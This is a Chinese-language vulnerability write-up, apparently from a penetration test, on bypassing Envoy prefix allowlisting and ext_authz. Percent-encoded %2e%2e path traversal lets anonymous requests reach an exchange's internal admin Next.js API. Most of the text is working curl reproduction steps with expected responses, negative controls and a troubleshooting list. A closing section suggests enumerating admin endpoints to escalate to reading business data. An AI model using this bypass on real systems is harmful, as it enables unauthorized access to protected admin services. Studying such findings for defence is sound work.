# Envoy 前缀白名单 + %2e%2e 归一化：路由隔离逃逸（access-control/validate control）

## 原理

边缘代理（Envoy）的 route 匹配与 ext_authz 判定发生在**百分号解码与点段折叠之前**，而 rewrite 后的路径在上游
（admin Next 应用 / 其前置网关）会再做一次 `%2e%2e` 解码 + `..` 折叠。于是：

```
边缘看到的路径：  /api/v2/applogic/public/%2e%2e/%2e%2e/%2e%2e/%2e%2e/api/health  -> 命中放行前缀
上游收到的路径：  /api/v2/applogic/public/../../../../api/health
上游归一化后：    /api/health                                                     -> 落在 admin 应用 /api
```

即“可路由的前缀段”被当成跳板，穿越到 exchange 宿主上**本不可路由**的 admin 应用。

两个变体的差别只在锚点与前置：

| 变体 | 锚点（白名单/放行前缀） | ../ 次数 | 前置 |
|---|---|---|---|
| A 匿名（本条目新增，优先） | `/api/v2/applogic/public`（4 段） | 4 | **无任何 Cookie**；ext_authz 对该小写 public 前缀直接放行，不校验会员会话 |
| B 会员会话 | `/api/v2/applogic`（3 段） | 2 | 任一有效会员会话 `_barong_session`；匿名同形态恒 401/36B |

## 前提

1. Envoy 前置的多宿主交易所：exchange 宿主只放行部分前缀（本案 `/api/v2/applogic/*`），
   `/api/*` 直连是边缘 route-miss 404（0B）。
2. 放行前缀被 rewrite 到 admin 应用（Next.js），且 admin 应用内同样有 `/api/*` 路由。
3. `curl --path-as-is --noproxy '*'`（关键：客户端/代理归一化会毁掉 `..`）。
4. ext_authz 的前缀匹配是**字面、大小写敏感**：`PUBLIC` 与大写变体不被当日志放行段（阴性对照）。

## 复现 A：匿名（无 Cookie）

```bash
T=https://<TARGET>

# 1) 基线：同前缀随机路径 -> 404 + 约 252.6KB Next 404 页（证明前缀本身被路由）
curl --noproxy '*' --path-as-is -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/api/v2/applogic/public/zzq26757rand"

# 2) 折回 admin 应用的 /api/health
curl --noproxy '*' --path-as-is -sS -D - \
  "$T/api/v2/applogic/public/%2e%2e/%2e%2e/%2e%2e/%2e%2e/api/health"
# 期望：200，application/json，{"status":"ok","timestamp":"..."}（54B），带 x-envoy-upstream-service-time

# 3) 确证落到 admin 应用：NextAuth csrf 的 callback-url 指向 admin 自身域
curl --noproxy '*' --path-as-is -sS -D - \
  "$T/api/v2/applogic/public/%2e%2e/%2e%2e/%2e%2e/%2e%2e/api/auth/csrf"
# 期望：200，80B，{"csrfToken":"..."}；
#   set-cookie: __Host-next-auth.csrf-token=...; __Secure-next-auth.callback-url=https%3A%2F%2Fadmin.<domain>

# 4) 匿名 session 端点
curl --noproxy '*' --path-as-is -sS -D - \
  "$T/api/v2/applogic/public/%2e%2e/%2e%2e/%2e%2e/%2e%2e/api/auth/session"
# 期望：200，2B，{}

# 5) 受保护 handler：admin 自身 NextAuth 中间件拦截（同时证明落点在 admin 路由表）
curl --noproxy '*' --path-as-is -sS -D - -o /dev/null \
  "$T/api/v2/applogic/public/%2e%2e/%2e%2e/%2e%2e/%2e%2e/api/users/search"
# 期望：307，52B，Location: /api/auth/signin?callbackUrl=%2Fapi%2Fusers%2Fsearch
# /api/custody/health 同形态 -> callbackUrl=%2Fapi%2Fcustody%2Fhealth

# 6) 阴性对照（大小写：大写前缀不被 ext_authz 放行）
curl --noproxy '*' --path-as-is -sS -i \
  "$T/api/v2/applogic/PUBLIC/%2e%2e/%2e%2e/%2e%2e/%2e%2e/api/health"
# 期望：401，36B，text/plain，{"errors":["authz.invalid_session"]}
```

3 段形态（`.../public/%2e%2e/%2e%2e/%2e%2e/api/health`）同样 200/54B，可作为深度容错。

## 复现 B：会员会话

```bash
C='Cookie: _barong_session=<member>'
curl --noproxy '*' -sS -o /dev/null -w '%{http_code}\n' -H "$C" \
  "$T/api/v2/barong/resource/users/me"                      # 验活 -> 200
curl --noproxy '*' --path-as-is -sS -D - -H "$C" \
  "$T/api/v2/applogic/%2e%2e/%2e%2e/api/health"             # -> 200/54B
curl --noproxy '*' --path-as-is -sS -D - -o /dev/null -H "$C" \
  "$T/api/v2/applogic/%2e%2e/%2e%2e/api/users/search"       # -> 307 callbackUrl=...
```

## 判据

| 项 | 成立表现 | 不成立/误判 |
|---|---|---|
| 路由隔离存在 | 直连 `/api/health` = 404 + `Content-Length: 0` | 直连已 200 → 无隔离，本原语无意义 |
| 匿名放行 | 小写 `/api/v2/applogic/public/` + `%2e%2e`×4 → 200 JSON / 307 带真实 callbackUrl，**无 Cookie** | 401/36B `authz.invalid_session` → 换小写或回退会员会话 |
| 大小写敏感 | `PUBLIC` 形态 → 401/36B | `PUBLIC` 也 200 → 放行规则更宽，需重估影响面 |
| 落点确认 | `__Secure-next-auth.callback-url` 指向 admin 域；admin 专属端点（/api/custody/health 等）307 而非 404 | 404/252KB Next 页 → 未归一化变体，或前缀未 rewrite |
| 深度 | 段数 = 锚点前缀实际段数（public 4、applogic 3） | 多/少一段 → 落到别处或 404 |

## 影响与边界

- 已证：匿名即可打穿边缘鉴权门 + 路由隔离，抵达 admin 应用 `/api` 命名空间；NextAuth 端点（csrf/session）匿名可读。
- 边界：admin 应用自身 NextAuth 中间件仍把敏感 handler 挡成 307 → `/api/auth/signin`，本轮未取得任何 admin 业务数据。
- 与会员会话变体的关系：同一原语的两条前置路径。匿名路径成立后，会员会话不再是必要条件（原 low 定级升为 medium）。
- 后续可做：沿同一折叠形态枚举 admin `/api/*`，寻找不走 NextAuth 的 handler（健康检查/认证类已知 200），一旦命中即可横向放大为业务数据读取。

## 常见失败原因

1. 忘了 `--path-as-is`：curl/编程语言 HTTP 库会先折叠 `..`，请求根本没带编码段。
2. 走了代理：缺 `--noproxy '*'`，代理会归一化或改写。
3. 用 `..%2f`、`%252e%252e`、`..;/` 代替 `%2e%2e/`：不触发同样的折叠，只得到约 252KB 的 Next 404 页。
4. 大小写写错：`PUBLIC` → `authz.invalid_session`。
5. 段数算错：以锚点前缀实际段深为准。
6. 用会员会话变体的经验直接套匿名：匿名走的是 `/public` 子前缀、多一级。
